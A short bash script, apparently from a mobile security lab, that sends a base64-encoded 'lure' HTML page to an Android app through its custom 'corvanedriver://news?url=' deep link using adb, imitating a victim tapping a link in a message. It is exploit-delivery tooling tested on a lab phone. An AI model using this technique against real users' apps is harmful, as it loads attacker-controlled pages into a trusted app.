#!/bin/bash
# Opens a link on the lab's phone, the way a tap in a message would. The
# page travels inside the link, so it needs no server and sends nothing.
cd "$(dirname "$0")" && source env.sh
adb shell "am start -W -a android.intent.action.VIEW -d \
 'corvanedriver://news?url=data:text/html;base64,$(base64 < lure/page.html |
 tr -d '\n' | sed 's/+/%2B/g; s/=/%3D/g')'" | grep -E "Activity|Error"
